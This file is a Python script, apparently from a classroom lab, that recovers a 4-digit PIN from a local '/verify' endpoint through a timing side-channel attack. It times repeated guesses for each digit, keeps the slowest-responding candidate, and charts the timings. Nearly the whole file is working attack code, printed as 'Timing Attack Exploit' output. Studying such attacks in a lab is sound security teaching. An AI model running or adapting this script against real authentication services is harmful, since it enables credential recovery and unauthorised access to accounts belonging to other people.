import sys
import time
import requests
import matplotlib
matplotlib.use("Agg")
import matplotlib.pyplot as plt

# Target configuration
URL = "http://127.0.0.1:5000/verify"
STUDENT_ID = "062"
HEADERS = {"X-Student-ID": STUDENT_ID, "Content-Type": "application/json"}

# Attack configuration parameters
PIN_LENGTH = 4
SAMPLES_PER_GUESS = 5
DIGITS = "0123456789"

timing_data = {}


def measure_response_time(candidate_pin: str) -> tuple[float, int]:
    """Sends a request to the target server and returns the elapsed time in milliseconds."""
    start_time = time.perf_counter()
    try:
        response = requests.post(
            URL, json={"pin": candidate_pin}, headers=HEADERS, timeout=5
        )
        elapsed_ms = (time.perf_counter() - start_time) * 1000
        return elapsed_ms, response.status_code
    except requests.RequestException as e:
        print(f"\n[!] Error connecting to target server: {e}")
        sys.exit(1)


def get_average_timing(candidate_pin: str, samples: int) -> tuple[float, bool]:
    """Averages response times across multiple samples to smooth out system noise."""
    total_time = 0.0
    success = False
    sample_count=0

    for _ in range(samples):
        elapsed_ms, status_code = measure_response_time(candidate_pin)
        total_time += elapsed_ms
        sample_count+=1
        

        if status_code == 200:
            success = True
            break

    avg_time = total_time / sample_count
    return avg_time, success


def recover_secret_pin():
    print("=" * 60)
    print(f" Starting Timing Attack Exploit against {URL}")
    print(f" Target Student ID : {STUDENT_ID}")
    print(f" Samples per guess : {SAMPLES_PER_GUESS}")
    print("=" * 60 + "\n")

    known_prefix = ""

    for position in range(PIN_LENGTH):
        print(f"[*] Attacking position {position + 1}/{PIN_LENGTH} "
              f"(known prefix so far: '{known_prefix}')")

        position_times = {}
        best_digit = None
        best_time = -1.0

        for digit in DIGITS:
            candidate = known_prefix + digit
            avg_time, success = get_average_timing(
                candidate, SAMPLES_PER_GUESS
            )

            position_times[digit] = avg_time

            marker = "  <-- HTTP 200!" if success else ""
            print(f"    candidate='{candidate}'  avg={avg_time:7.3f} ms{marker}")

            if success:
                known_prefix = candidate
                timing_data[position] = position_times

                print(f"[+] Position {position + 1} recovered digit: '{digit}' "
                      f"(prefix now: '{known_prefix}')\n")

                plot_timing_charts(timing_data)

                print("\n" + "=" * 60)
                print(f"[+] VERIFIED! Recovered PIN: {known_prefix}")
                print("=" * 60)

                return known_prefix

            if avg_time > best_time:
                best_time = avg_time
                best_digit = digit

        timing_data[position] = position_times
        known_prefix += best_digit

        print(f"[+] Position {position + 1} recovered digit: '{best_digit}' "
              f"(prefix now: '{known_prefix}')\n")

    # Final verification check
    print("[*] Verifying recovered PIN with server...")
    avg_time, is_success = get_average_timing(known_prefix, samples=1)

    if is_success:
        print("\n" + "=" * 60)
        print(f"[+] VERIFIED! Recovered PIN: {known_prefix}")
        print("=" * 60)
    else:
        print("\n[-] Failed to verify recovered PIN. Consider increasing SAMPLES_PER_GUESS.")

    plot_timing_charts(timing_data)
    return known_prefix

def plot_timing_charts(timing_data):
    n_positions = len(timing_data)
    if n_positions == 0:
        return

    fig, axes = plt.subplots(n_positions, 1, figsize=(8, 4 * n_positions))
    if n_positions == 1:
        axes = [axes]

    for pos in sorted(timing_data.keys()):
        ax = axes[pos]
        digit_times = timing_data[pos]
        digits = list(digit_times.keys())
        times = [digit_times[d] for d in digits]

        colors = ["#4C86D6"] * len(digits)
        max_idx = times.index(max(times))
        colors[max_idx] = "#E4572E"

        ax.barh(digits, times, color=colors)
        ax.set_xlabel("Average response time (ms)")
        ax.set_ylabel("Candidate digit")
        ax.set_title(f"Position {pos + 1} -- timing per candidate digit")
        ax.invert_yaxis()

    plt.tight_layout()
    out_path = "timing_analysis.png"
    plt.savefig(out_path, dpi=150)
    print(f"[+] Saved timing chart to {out_path}")

if __name__ == "__main__":
    recover_secret_pin()